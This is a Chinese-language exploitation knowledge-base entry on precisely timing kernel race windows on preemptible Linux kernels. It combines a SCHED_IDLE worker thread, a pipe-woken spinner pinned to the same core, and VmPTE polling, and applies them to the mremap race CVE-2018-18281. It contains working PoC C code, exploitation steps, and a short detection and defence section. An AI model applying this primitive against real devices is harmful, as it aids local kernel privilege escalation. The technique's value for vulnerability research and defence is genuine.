---
id: binary-pwn-kernel-sched-idle-pipe-spinner-vmpte-race-window-timing
title: 抢占式内核竞态窗口精确定时：SCHED_IDLE 降权目标线程 + 管道阻塞的普通优先级 spinner 抢占 + 轮询 VmPTE 判断页表分配时刻
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-race-window-timing-sched-idle-pipe-spinner-vmpte
tags:
- pwn
- kernel
- race
- sched-idle
- pipe
- vmpte
- timing
- preempt
- linux
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T15:00:49+08:00'
  notes: 已对照原文全文与img33-36核对：SCHED_IDLE 降权 idle_worker（sched_setscheduler(0,SCHED_IDLE,&param)+sleep(2)+mremap）、普通优先级 spinner 阻塞在 spinner_cont_pipe read 等唤醒、get_pt_size 用 pread 读 /proc/<pid>/status 解析 VmPTE:、主循环 VmPTE 变化瞬间 write 管道，PoC 与截图代码一致；原文依据为 Pixel 2 的 CONFIG_PREEMPT 内核。原文无受影响版本与 CVE，未设版本；无来源/URL残留；修正条件列表一处括号笔误（不持有 spin_lock 等）。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-sched-idle-pipe-spinner-vmpte-race-window-timing/
draft: false
kb_aliases:
- SCHED_IDLE 抢占定时
- pipe spinner 抢占内核路径
- VmPTE 监控竞态窗口
- mremap 竞态窗口定时
- 抢占式内核竞态精确定时
---

## 一句话结论

在 CONFIG_PREEMPT 的内核上，把执行内核路径的目标线程降到 SCHED_IDLE 并与一个普通优先级的 spinner 线程绑在同一 CPU 核；spinner 先阻塞在管道 `read()` 上，主线程轮询 `/proc/<pid>/status` 的 `VmPTE` 字段，等内核路径完成页表分配（VmPTE 变大）的瞬间 `write` 管道唤醒 spinner 抢占 SCHED_IDLE 线程——就能把抢占点卡在内核路径的精确位置（典型：`mremap` 的 `move_ptes` 解锁新页表之后、`flush_tlb_range` 之前），从而把极窄的竞争窗口拉长到可操作。

## 原理

- **可抢占内核**：`CONFIG_PREEMPT` 内核须在执行期间可以在任意时刻被抢占（除自旋锁等禁用抢占的区间）；高优先级线程一旦变为可运行，调度器立刻切换。Pixel 2 用的就是 `CONFIG_PREEMPT` 内核。
- **SCHED_IDLE 降权**：`sched_setscheduler(0, SCHED_IDLE, &param)` 把目标线程设为空闲级策略，任何 `SCHED_NORMAL`（默认优先级）线程变为可运行都能立即抢占它。
- **管道阻塞 — 定时唤醒**：spinner 线程（普通优先级）先 `read(spinner_cont_pipe[0], &c, 1)` 阻塞睡眠、不占 CPU；到时机由主线程 `write(spinner_cont_pipe[1], "x", 1)` 唤醒它 → 它一变可运行就抢占同核的 SCHED_IDLE 线程。被抢占的线程停在当前内核指令处，且只要 spinner 不让出 CPU 就一直得不到调度。
- **时机判断（VmPTE）**：`/proc/<pid>/status` 里的 `VmPTE` 字段表示该进程页表占用的内存量。`mremap` 在 `move_page_tables`/`move_ptes` 里为新页表分配页表页时该值增长；主线程循环 `pread(status_fd, buf, 0x1000, 0)` 解析 `VmPTE:` 行（`get_pt_size`），发现值变化（`nsize != orig`）就写管道唤醒 spinner。这比盲定时可靠，能把抢占点对在页表刚分配完的时刻。
- **配合过的用例**：CVE-2018-18281 中把 `SCHED_IDLE` 的 mremap 线程卡在 `move_ptes` 解锁新页表之后、`flush_tlb_range` 之前，超时窗口里由另一路径 ftruncate 释放页并重分配（见 [[binary-pwn-kernel-cve-2018-18281-mremap-move-ptes-tlb-flush-race-page-uaf]]）。

## 触发条件

- 内核配置 `CONFIG_PREEMPT`（可抢占）；
- 能创建线程并使用 `sched_setscheduler(tid, SCHED_IDLE, ...)`、`sched_setaffinity` 绑核；
- 存在能反映内核路径进度的可观测内核计量（如 `/proc/<pid>/status` 的 `VmPTE`；同族字段 VmRSS 等）；
- 目标内核路径在「需要被卡住」的位置没有禁用抢占（不持有 spin_lock 等）；
- 普通用户权限即可（调度策略设置自身线程、读 /proc 自身 status 均不需特权）。

## 利用步骤

1. worker 线程 `pin_to(CORE_X)` 绑核，`sched_setscheduler(0, SCHED_IDLE, &param)`；先 `write(worker_launch_pipe[1], "X", 1)` 报到位。
2. spinner 线程同样绑 CORE_X（默认 SCHED_NORMAL），`read(spinner_cont_pipe[0], &c, 1)` 阻塞等唤醒。
3. worker `sleep(2)` 后调用要卡住的内核路径（如 `mremap(ADDR1, AREA_SIZE, AREA_SIZE, MREMAP_FIXED|MREMAP_MAYMOVE, ADDR2)`）。
4. 主线程开 `/proc/<worker_pid>/status` 的 fd，循环 `get_pt_size(fd)` 读 `VmPTE`；初始化 `orig=值`，当 `nsize != orig`（页表增长）时 `write(spinner_cont_pipe[1], "x", 1)` 唤醒 spinner（只写一次，置 `bumped=1`）。
5. spinner 抢占 worker → worker 被冻在目标位置；主线程完成窗口内操作（如触发 ftruncate/重分配）后再让 spinner 退出/让出。
6. 若窗口错过（VmPTE 未按预期变化），释放 worker/spinner 并重来。

## PoC

```c
// worker 线程
void *idle_worker(void *dummy) {
    worker_tid = syscall(__NR_gettid);
    if (write(worker_launch_pipe[1], "X", 1) != 1) errx(1, "write wlp");
    struct sched_param param = { .sched_priority = 0 };
    if (sched_setscheduler(0, SCHED_IDLE, &param)) err(1, "sched_setscheduler");
    sleep(2);
    if (mremap(ADDR1, AREA_SIZE, AREA_SIZE, MREMAP_FIXED|MREMAP_MAYMOVE, ADDR2) != ADDR2)
        err(1, "mremap");
    while (1) pause();
}
```

```c
// spinner 线程：普通优先级，阻塞在管道上等唤醒
void *spinner(void *dummy) {
    spinner_tid = syscall(__NR_gettid);
    if (write(worker_launch_pipe[1], "X", 1) != 1) errx(1, "write wlp");
    char scpc;
    if (read(spinner_cont_pipe[0], &scpc, 1) != 1) errx(1, "read scp");
    while (1);   // 被唤醒后立即抢占 SCHED_IDLE 的 worker
}
```

```c
// 主线程：轮询 VmPTE，变化瞬间唤醒 spinner
unsigned long orig = get_pt_size(status_fd);
int bumped = 0;
while (1) {
    unsigned long nsize = get_pt_size(status_fd);
    if (nsize != orig) {
        if (!bumped) {
            if (write(spinner_cont_pipe[1], "x", 1) != 1) errx(1, "spinner_cont_pipe");
            bumped = 1;
        }
    }
    orig = nsize;
}

unsigned long get_pt_size(int status_fd) {
    char buf[0x1000 + 1];
    ssize_t res = pread(status_fd, buf, 0x1000, 0);
    if (res <= 0) err(1, "status read");
    buf[res] = 0;
    char *p = strstr(buf, "VmPTE:");
    if (!p) errx(1, "bad status");
    p += 6;
    while (*p == '\t' || *p == ' ') p++;
    return strtoul(p, NULL, 10);
}
```

## 变体与关联

- 关联：[[binary-pwn-kernel-cve-2018-18281-mremap-move-ptes-tlb-flush-race-page-uaf]]（把本手法用于 mremap move_ptes 窗口的完整利用）、[[binary-pwn-kernel-cve-2023-6546-n-gsm-race-dlci-uaf-sched-window]]（同类的 SCHED_IDLE + 同 CPU 忙循环线程饿死扩窗，未用管道与 VmPTE 精确定时）。
- 变体：被唤醒的 spinner 可用 futex/eventfd 代替管道；观察量可换其它 /proc 字段或计数器；也可只用 SCHED_IDLE + 忙循环粗放扩窗（不精确定时）。
- 边界：非抢占内核（CONFIG_PREEMPT_NONE/VOLUNTARY）不成立；内核路径若处在 spin_lock 等禁用抢占区间则抢占不了；VmPTE 变化滞后或被其它页表分配干扰时会定错时。

## 检测与防御

- 检测：线程被设为 `SCHED_IDLE` 并同核绑定、另一线程阻塞在管道上随后被唤醒造成 CPU 饥饿；高频读 `/proc/self/status` 轮询 VmPTE；`mremap(MREMAP_FIXED|MREMAP_MAYMOVE)` + `ftruncate` 并发；被抢占线程长时间不返回。
- 防御：修复对应的竞态根因（如 CVE-2018-18281 把 flush 提前到解锁新页表前）；限制/审计 SCHED_IDLE 的使用与轮询 /proc 的异常行为；内核侧在竞态路径上关闭抢占窗口或加锁。
